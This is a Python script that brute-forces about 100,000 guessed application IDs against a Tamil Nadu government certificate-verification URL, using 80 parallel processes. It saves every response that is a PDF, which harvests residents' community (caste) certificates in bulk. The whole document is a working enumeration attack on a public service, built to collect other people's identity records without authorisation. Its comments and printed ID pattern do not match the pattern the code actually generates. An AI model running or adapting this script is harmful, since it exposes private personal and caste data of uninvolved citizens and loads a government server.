import requests
import multiprocessing
import os
import time
from datetime import datetime
import itertools

OUTPUT_DIR = "Thiruvallur_2015_double"
os.makedirs(OUTPUT_DIR, exist_ok=True)

# Global counter for valid PDFs printed
valid_pdfs_found = 0
max_valid_to_print = 10


def print_valid_pdf(app_id, count, file_path, file_size):
    """Print valid PDF details to terminal"""
    print("\n" + "=" * 80)
    print(f"🎯 VALID PDF #{count}")
    print("=" * 80)
    print(f"🆔 Application ID: {app_id}")
    print(
        f"🌐 URL: https://edistricts.tn.gov.in/revenue/verifyCommunity.html?applId={app_id}&certificateGenerateBy=Public&dncType=")
    print(f"📄 PDF File: {file_path}")
    print(f"📊 File Size: {file_size:,} bytes")
    print("=" * 80)
    print("🔔 PDF SAVED! Press Enter to continue...")
    input()  # Wait for user to press Enter


def generate_app_ids():
    """Generate all possible application IDs based on the pattern"""
    # Characters that can vary: 6,7,8,9,A,B,C,D,E,F
    hex_chars = ['6', '7', '8', '9', 'A', 'B', 'C', 'D', 'E', 'F']

    # Generate all combinations
    # Positions 1-4: vary, Position 5: fixed '6', Position 6: vary, Rest: fixed '8E6A687C86'
    app_ids = []

    for pos1 in hex_chars:
        for pos2 in hex_chars:
            for pos3 in hex_chars:
                for pos4 in hex_chars:
                    for pos6 in hex_chars:
                        app_id = f"{pos1}{pos2}{pos3}{pos4}7{pos6}8D6A687B86"
                        app_ids.append(app_id)

    return app_ids


def is_valid_pdf(content):
    """Check if content is a valid PDF"""
    if not content:
        return False

    # Check PDF header
    if content.startswith(b'%PDF-'):
        return True

    # Check for common PDF indicators
    if b'%PDF' in content[:100]:
        return True

    return False


def scrape_app_id_batch(app_id_batch):
    """Scrape a batch of application IDs"""
    global valid_pdfs_found, max_valid_to_print

    valid_count = 0
    invalid_count = 0
    local_valid_printed = 0
    batch_name = f"{app_id_batch[0][:4]}_{app_id_batch[-1][:4]}"

    # Setup session for better performance
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
    })

    try:
        for i, app_id in enumerate(app_id_batch):
            url = f"https://edistricts.tn.gov.in/revenue/verifyCommunity.html?applId={app_id}&certificateGenerateBy=Public&dncType="

            print(f"[{batch_name}] 🔍 {app_id} ({i + 1}/{len(app_id_batch)})", flush=True)

            try:
                response = session.get(url, timeout=15)

                if response.status_code == 200:
                    content = response.content

                    # Check if response is a valid PDF
                    if is_valid_pdf(content) and len(content) > 1000:  # Valid PDF with reasonable size

                        # Save PDF file
                        pdf_filename = f"certificate_{app_id}.pdf"
                        pdf_path = os.path.join(OUTPUT_DIR, pdf_filename)

                        with open(pdf_path, 'wb') as f:
                            f.write(content)

                        valid_count += 1

                        # Print valid PDF details if we haven't reached the limit
                        if valid_pdfs_found < max_valid_to_print:
                            valid_pdfs_found += 1
                            local_valid_printed += 1
                            print_valid_pdf(app_id, valid_pdfs_found, pdf_filename, len(content))

                        print(f"[{batch_name}] ✅ Valid PDF saved: {pdf_filename} ({len(content):,} bytes)")
                        print(f"[{batch_name}] 📊 Total PDFs found in batch: {valid_count}")

                    else:
                        # Not a valid PDF or too small
                        invalid_count += 1
                        print(f"[{batch_name}] ❌ Invalid response (not PDF or too small)")

                else:
                    # Non-200 status code
                    invalid_count += 1
                    print(f"[{batch_name}] ❌ HTTP {response.status_code}")

            except requests.exceptions.Timeout:
                invalid_count += 1
                print(f"[{batch_name}] ❌ Timeout")

            except requests.exceptions.RequestException as e:
                invalid_count += 1
                print(f"[{batch_name}] ❌ Request error: {e}")

            except Exception as e:
                invalid_count += 1
                print(f"[{batch_name}] ❌ Error saving PDF: {e}")

            # Small delay to avoid overwhelming the server
            time.sleep(0.2)

    finally:
        session.close()
        print(f"[{batch_name}] ✅ Batch completed: {valid_count} PDFs saved, {invalid_count} invalid", flush=True)
        return {
            "batch": batch_name,
            "valid_count": valid_count,
            "invalid_count": invalid_count,
            "valid_printed": local_valid_printed
        }


def chunk_list(lst, chunk_size):
    """Divide list into chunks of specified size"""
    for i in range(0, len(lst), chunk_size):
        yield lst[i:i + chunk_size]


def process_results(results):
    """Process and display final statistics"""
    total_valid = sum(r.get('valid_count', 0) for r in results if r)
    total_invalid = sum(r.get('invalid_count', 0) for r in results if r)
    total_printed = sum(r.get('valid_printed', 0) for r in results if r)
    successful_batches = len([r for r in results if r and r.get('valid_count', 0) > 0])

    print("\n" + "🎉" * 50)
    print("SCRAPING COMPLETED!")
    print("🎉" * 50)
    print(f"📊 Total batches with valid PDFs: {successful_batches}")
    print(f"📄 Total PDF certificates found: {total_valid:,}")
    print(f"❌ Total invalid responses: {total_invalid:,}")
    print(f"🖨️ PDF details displayed: {total_printed}")
    print(f"💾 PDFs saved to: {OUTPUT_DIR}/")
    if total_valid + total_invalid > 0:
        print(f"📈 Success rate: {(total_valid / (total_valid + total_invalid)) * 100:.2f}%")
    print("🎉" * 50)


if __name__ == "__main__":
    print("🎯 Tamil Nadu Community Certificate PDF Downloader")
    print("🚀 Starting automatic PDF certificate scraping...")
    print("📄 Will download and save PDF certificates")
    print("🔔 Will show first 10 PDFs found and wait for Enter")
    print("⚡ Using requests for maximum speed")
    print("\n📝 Pattern: [XXXX]6[X]8E6A687C86 where X = 6,7,8,9,A,B,C,D,E,F")
    print("⚡ Press Ctrl+C to stop gracefully at any time")
    print("=" * 80)

    # Generate all possible application IDs
    all_app_ids = generate_app_ids()
    total_combinations = len(all_app_ids)

    print(f"📊 Total combinations to test: {total_combinations:,}")
    print(f"🔢 Pattern: 10^4 × 1 × 10 = {10 ** 4 * 1 * 10:,} combinations")

    # Divide into batches for multiprocessing
    batch_size = 100  # Smaller batches for PDF downloads
    batches = list(chunk_list(all_app_ids, batch_size))
    total_batches = len(batches)

    print(f"📦 Divided into {total_batches} batches of {batch_size} IDs each")

    # Using 80 processes - maximize your system utilization for I/O-bound tasks
    pool_size = 80
    print(f"⚙️ Using {pool_size} worker processes (maximizing I/O throughput on your system)")
    print(f"📁 PDFs will be saved to: {OUTPUT_DIR}/")

    start_time = time.time()

    try:
        with multiprocessing.Pool(pool_size) as pool:
            results = pool.map(scrape_app_id_batch, batches)

        # Process final results
        process_results(results)

        end_time = time.time()
        duration = end_time - start_time

        print(f"\n⏱️ Total execution time: {duration / 3600:.2f} hours")
        print(f"⚡ Average time per combination: {duration / total_combinations:.3f} seconds")

    except KeyboardInterrupt:
        print("\n⚠️ Interrupted by user. PDFs found so far are saved.")
    except Exception as e:
        print(f"\n💥 Error during processing: {e}")

    print(f"\n✅ All done! Check {OUTPUT_DIR}/ folder for downloaded PDF certificates.")
